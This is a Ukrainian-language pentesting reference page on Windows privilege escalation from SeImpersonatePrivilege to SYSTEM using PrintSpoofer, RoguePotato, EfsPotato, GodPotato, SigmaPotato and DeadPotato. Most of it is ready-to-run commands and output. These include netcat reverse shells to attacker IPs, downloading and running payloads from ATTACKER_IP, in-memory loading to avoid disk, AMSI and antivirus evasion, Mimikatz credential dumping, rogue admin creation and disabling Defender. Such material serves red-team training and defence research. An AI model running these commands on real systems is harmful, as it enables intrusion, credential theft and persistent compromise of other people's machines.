# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato не працює** у Windows Server 2019 і Windows 10 build 1809 та новіших версіях. Однак [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) можна використовувати, щоб **застосувати ті самі привілеї та отримати доступ на рівні `NT AUTHORITY\SYSTEM`**. У цій [публікації в блозі](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) докладно розглянуто інструмент `PrintSpoofer`, який можна використовувати для зловживання привілеями імперсоналізації на хостах Windows 10 і Server 2019, де JuicyPotato більше не працює.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Сучасною альтернативою, яку часто оновлюють у 2024–2025 роках, є SigmaPotato (форк GodPotato), що додає використання рефлексії .NET у пам’яті та розширену підтримку ОС. Нижче наведено короткі інструкції з використання, а репозиторій — у розділі References.

Дотичні сторінки для ознайомлення та ручних методів:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Вимоги та типові підводні камені

Усі наведені нижче методи ґрунтуються на зловживанні привілейованою службою, що підтримує імперсоналізацію, з контексту, який має один із таких привілеїв:

- SeImpersonatePrivilege (найпоширеніший) або SeAssignPrimaryTokenPrivilege
- Високий рівень цілісності не потрібен, якщо токен уже має SeImpersonatePrivilege (типово для багатьох облікових записів служб, таких як IIS AppPool, MSSQL тощо)

Швидка перевірка привілеїв:

```cmd
whoami /priv | findstr /i impersonate
```

Оперативні примітки:

- Якщо ваша оболонка працює з обмеженим токеном без SeImpersonatePrivilege (поширена ситуація для Local Service/Network Service у деяких контекстах), відновіть привілеї облікового запису за замовчуванням за допомогою FullPowers, а потім запустіть Potato. Приклад: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Токен процесу може мати менше привілеїв, ніж інший токен того самого облікового запису служби або сеансу входу. У деяких конфігураціях клієнт іменованого каналу в тому самому сеансі може надати доступ до іншого токена з SeImpersonatePrivilege, але налаштований для служби параметр `RequiredPrivileges` і вивід `whoami /priv` описують різні речі й не доводять, що такий токен доступний. Перш ніж розглядати шлях із уособленням, перевірте фактичний токен.
- Для роботи PrintSpoofer потрібна запущена служба Print Spooler, доступна через локальну кінцеву точку RPC (spoolss). У посилено захищених середовищах, де Spooler вимкнено після PrintNightmare, віддавайте перевагу RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- Для роботи RoguePotato потрібен доступний через TCP/135 резолвер OXID. Якщо вихідний трафік заблоковано, скористайтеся ретранслятором/засобом для пробросу портів (див. приклад нижче). Перевірте прапорці, які підтримує використовувана збірка.
- EfsPotato/SharpEfsPotato використовують уразливості MS-EFSR; якщо один канал заблоковано, спробуйте альтернативні канали (lsarpc, efsrpc, samr, lsass, netlogon).
- Помилка 0x6d3 під час RpcBindingSetAuthInfo зазвичай вказує на невідому/непідтримувану службу автентифікації RPC; спробуйте інший канал/транспорт або переконайтеся, що цільова служба запущена.
- «Все-в-одному» форки, як-от DeadPotato, містять додаткові модулі для корисного навантаження (Mimikatz/SharpHound/Defender off), які записують дані на диск; очікуйте вищого рівня виявлення EDR порівняно зі спрощеними оригіналами.

## <span class="translation-source-anchor" id="quick-demo"></span>Швидка демонстрація

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Примітки:
- Можна використовувати -i, щоб запустити інтерактивний процес у поточній консолі, або -c, щоб виконати однорядкову команду.
- Потрібна служба Spooler. Якщо її вимкнено, це не спрацює.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

У [описі використання в upstream](https://github.com/antonioCoco/RoguePotato#usage) параметр `-e` задає команду, `-l` вибирає порт локального резолвера, а необов’язковий `-c` задає CLSID. Якщо активація COM запускає службу, шлях до виконуваного файла якої вже було змінено, ця служба може виконати змінену команду незалежно від імперсонації токена; перевірте конфігурацію служби, перш ніж приписувати спостережуване виконання від імені SYSTEM цій техніці.

Якщо вихідний порт 135 заблоковано, перенаправте резолвер OXID через socat на вашому редиректорі:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato — це новий примітив зловживання COM, випущений наприкінці 2022 року, який націлений на службу **PrintNotify**, а не Spooler/BITS. Бінарний файл створює екземпляр COM-сервера PrintNotify, підміняє його фальшивим `IUnknown`, а потім запускає привілейований зворотний виклик через `CreatePointerMoniker`. Коли служба PrintNotify (яка працює від імені **SYSTEM**) підключається у відповідь, процес дублює отриманий токен і запускає передане корисне навантаження з повними привілеями.<sup>[[13]](#references)</sup>

Основні примітки щодо роботи:

* Працює у Windows 10/11 і Windows Server 2012–2022, якщо встановлена служба Print Workflow/PrintNotify (вона присутня, навіть коли застарілу службу Spooler вимкнено після PrintNightmare).
* Потрібно, щоб контекст виклику мав привілей **SeImpersonatePrivilege** (типово для IIS APPPOOL, MSSQL і облікових записів служб запланованих завдань).
* Приймає як безпосередню команду, так і інтерактивний режим, щоб ви могли залишатися в початковій консолі. Приклад:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Оскільки він повністю заснований на COM, не потрібні ані прослуховувачі іменованих каналів, ані зовнішні перенаправлювачі, що робить його готовою заміною на хостах, де Defender блокує RPC-прив’язування RoguePotato.

Такі оператори, як Ink Dragon, запускають PrintNotifyPotato одразу після отримання RCE через ViewState у SharePoint, щоб перейти від робочого процесу `w3wp.exe` до SYSTEM перед встановленням ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Порада: Якщо один іменований канал не працює або EDR блокує його, спробуйте інші підтримувані канали:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Примітки:
- Працює у Windows 8/8.1–11 і Server 2012–2022, якщо наявний SeImpersonatePrivilege.
- Візьміть бінарний файл, що відповідає встановленому середовищу виконання (наприклад, `GodPotato-NET4.exe` на сучасному Server 2022).
- Якщо вашим початковим примітивом виконання є вебшелл/UI з короткими тайм-аутами, розмістіть корисне навантаження як скрипт і попросіть GodPotato запустити його замість довгої вбудованої команди.<sup>[[12]](#references)</sup>

Швидкий шаблон розміщення у доступному для запису вебкорені IIS:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![зображення](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato пропонує два варіанти для службових об’єктів DCOM, для яких за замовчуванням встановлено RPC_C_IMP_LEVEL_IMPERSONATE. Зберіть або використайте надані двійкові файли та виконайте свою команду:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (оновлений форк GodPotato)

SigmaPotato додає сучасні зручні функції, як-от виконання в пам’яті за допомогою рефлексії .NET і допоміжний засіб для створення PowerShell-реверс-шелла.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Додаткові можливості у збірках 2024–2025 років (v1.2.x):
- Вбудований прапорець зворотної оболонки `--revshell` і зняття обмеження PowerShell у 1024 символи, тож можна запускати довгі payload-и для обходу AMSI за один раз.
- Синтаксис, зручний для рефлексії (`[SigmaPotato]::Main()`), а також примітивний трюк для обходу антивірусів через `VirtualAllocExNuma()`, щоб збити з пантелику прості евристичні механізми.
- Окремий `SigmaPotatoCore.exe`, скомпільований для .NET 2.0, для середовищ PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (переробка GodPotato з модулями, 2024 рік)

DeadPotato зберігає ланцюжок імперсонації OXID/DCOM від GodPotato, але містить допоміжні засоби після експлуатації, щоб оператори могли відразу отримати права SYSTEM і виконати закріплення в системі чи збір даних без додаткових інструментів.<sup>[[15]](#references)</sup>

Поширені модулі (для всіх потрібен SeImpersonatePrivilege):

- `-cmd "<cmd>"` — запустити довільну команду від імені SYSTEM.
- `-rev <ip:port>` — швидко відкрити зворотну оболонку.
- `-newadmin user:pass` — створити локального адміністратора для закріплення в системі.
- `-mimi sam|lsa|all` — розмістити на диску й запустити Mimikatz для викрадення облікових даних (залишає сліди на диску, дуже помітно).
- `-sharphound` — запустити збір даних SharpHound від імені SYSTEM.
- `-defender off` — вимкнути захист Defender у реальному часі (дуже помітно).

Приклади однорядкових команд:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Оскільки він постачається з додатковими бінарними файлами, очікуйте більше спрацювань AV/EDR; коли важлива непомітність, використовуйте компактніші GodPotato/SigmaPotato.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [PrintSpoofer — зловживання привілеями імперсонації у Windows 10 і Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [JuicyPotato більше не працює? Стара історія, вітаємо RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers — відновлення привілеїв токена за замовчуванням для службових облікових записів](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — витік NTLM через WMP → з’єднання NTFS через junction із коренем вебсайту для RCE → FullPowers + GodPotato для отримання SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — макрос LibreOffice → вебшелл IIS → GodPotato для отримання SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research — усередині Ink Dragon: розкриття ретрансляційної мережі та внутрішніх механізмів прихованої наступальної операції](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato — переробка GodPotato із вбудованими модулями post-ex](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
